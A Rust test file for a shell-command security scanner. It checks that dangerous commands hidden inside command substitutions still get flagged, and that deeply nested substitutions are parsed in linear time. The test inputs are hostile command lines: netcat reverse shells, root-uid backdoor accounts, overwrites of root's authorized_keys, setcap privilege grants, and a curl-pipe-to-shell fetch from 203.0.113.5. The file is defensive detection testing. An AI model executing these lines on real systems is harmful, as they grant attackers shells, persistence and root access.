//! A command substitution in the middle of a command is a command of its own, and the command
//! around it keeps the words after it: 0.40.65 split `useradd -p $(openssl passwd x) -o -u 0 evil`
//! in two and lost the options. Each line's level is at least what 0.40.64 gave.

use scanner::config::Config;
use scanner::modules::common::analyze_command;
use scanner::Severity;

fn worst(line: &str) -> Option<Severity> {
    analyze_command(line, &Config::default()).iter().map(|i| i.severity).max()
}

#[test]
fn a_substitution_in_the_middle_keeps_the_command_around_it_at_least_as_0_40_64_judged_it() {
    for (line, level) in [
        ("useradd -p $(openssl passwd -1 x) -o -u 0 evil", Severity::High),
        ("useradd -m -p $(openssl passwd x) -G sudo evil", Severity::High),
        ("usermod -p \"$(openssl passwd -6 x)\" -aG sudo anna", Severity::High),
        ("usermod -c \"$(date)\" -aG sudo anna", Severity::High),
        ("python3 -W \"$(true)\" -c 'import socket'", Severity::Critical),
        ("cp \"$(mktemp)\" /root/.ssh/authorized_keys", Severity::Critical),
        ("setcap $(cat c) cap_setuid+ep /usr/bin/python3", Severity::High),
        ("nc $(cat /tmp/ip) 443 -e /bin/sh", Severity::Critical),
        ("curl \"$(cat /tmp/u)\" -o /root/.ssh/authorized_keys", Severity::Critical),
        // the same with backquotes and process substitution
        ("useradd -p `openssl passwd x` -o -u 0 evil", Severity::High),
        ("nc `cat /tmp/ip` 443 -e /bin/sh", Severity::Critical),
        ("cp <(curl -s x) /root/.ssh/authorized_keys", Severity::Critical),
        // missed in 0.40.64 too: a program looked up, and an unknown word before the code option
        ("$(which nc) -e /bin/sh 1.2.3.4 443", Severity::Critical),
        ("$(command -v nc) -e /bin/sh 1.2.3.4 443", Severity::Critical),
        ("$(which python3) -c 'import socket'", Severity::Critical),
        ("python3 $(true) -c 'import socket'", Severity::Critical),
    ] {
        let got = worst(line);
        assert!(got >= Some(level), "{line}: {got:?}, wanted at least {level:?}");
    }
}

/// 0.40.67: a word that is only `$(which X)` is X wherever it stands, after `sudo` or `exec` too,
/// and a substitution beside a word or an operator gives nothing (`$(true)python3`, `|$(true)
/// chpasswd`, `n$(true)c`): each line is judged at least as the line without it.
#[test]
fn a_program_looked_up_after_a_wrapper_and_a_substitution_inside_a_word_are_judged() {
    for (line, plain) in [
        ("sudo $(which python3) -c 'import socket'", "sudo python3 -c 'import socket'"),
        ("exec $(which nc) -e /bin/sh 1.2.3.4 443", "exec nc -e /bin/sh 1.2.3.4 443"),
        ("sudo `which usermod` -aG sudo anna", "sudo usermod -aG sudo anna"),
        ("sudo $(command -v useradd) -o -u 0 evil", "sudo useradd -o -u 0 evil"),
        ("$(true)python3 -c 'import socket'", "python3 -c 'import socket'"),
        ("echo root:x |$(true) chpasswd", "echo root:x | chpasswd"),
        ("n$(true)c -e /bin/sh 1.2.3.4 443", "nc -e /bin/sh 1.2.3.4 443"),
    ] {
        let level = worst(plain).expect("the plain line is judged");
        assert!(level >= Severity::High, "{plain}: {level:?}");
        let got = worst(line);
        assert!(got >= Some(level), "{line}: {got:?}, wanted at least {level:?}");
    }
    // the netcat finding names -e again
    let issues = analyze_command("nc $(cat /tmp/ip) 443 -e /bin/sh", &Config::default());
    assert!(issues.iter().any(|i| i.reason.starts_with("netcat with -e")), "{issues:?}");
}

#[test]
fn the_command_inside_a_substitution_is_still_judged() {
    for line in [
        "x=$(python3 -c 'import socket,os,pty;s=socket.socket()')",
        "echo \"$(nc -e /bin/sh 1.2.3.4 443)\"",
        "echo `usermod -aG sudo anna`",
        "a$(curl -s http://203.0.113.5/x | sh)b",
    ] {
        assert!(worst(line) >= Some(Severity::High), "{line}: {:?}", worst(line));
    }
    // a harmless substitution in a harmless command stays quiet
    for line in ["echo \"today is $(date)\"", "cp $(mktemp) ./notes.txt", "ls $(which ls)"] {
        assert!(worst(line) < Some(Severity::Medium), "{line}: {:?}", analyze_command(line, &Config::default()));
    }
}

#[test]
fn many_nested_substitutions_take_time_in_proportion_to_the_length() {
    use std::time::Instant;
    let nested = |n: usize| format!("{}x{}", "echo $(".repeat(n), ")".repeat(n));
    let cfg = Config::default();
    let time = |n: usize| {
        let line = nested(n);
        (0..3)
            .map(|_| {
                let start = Instant::now();
                analyze_command(&line, &cfg);
                start.elapsed()
            })
            .min()
            .expect("three runs")
    };
    let (half, full) = (time(20_000), time(40_000));
    assert!(full < std::time::Duration::from_secs(5), "{full:?}");
    assert!(full < half * 3 + std::time::Duration::from_millis(50), "half {half:?}, full {full:?}");
}
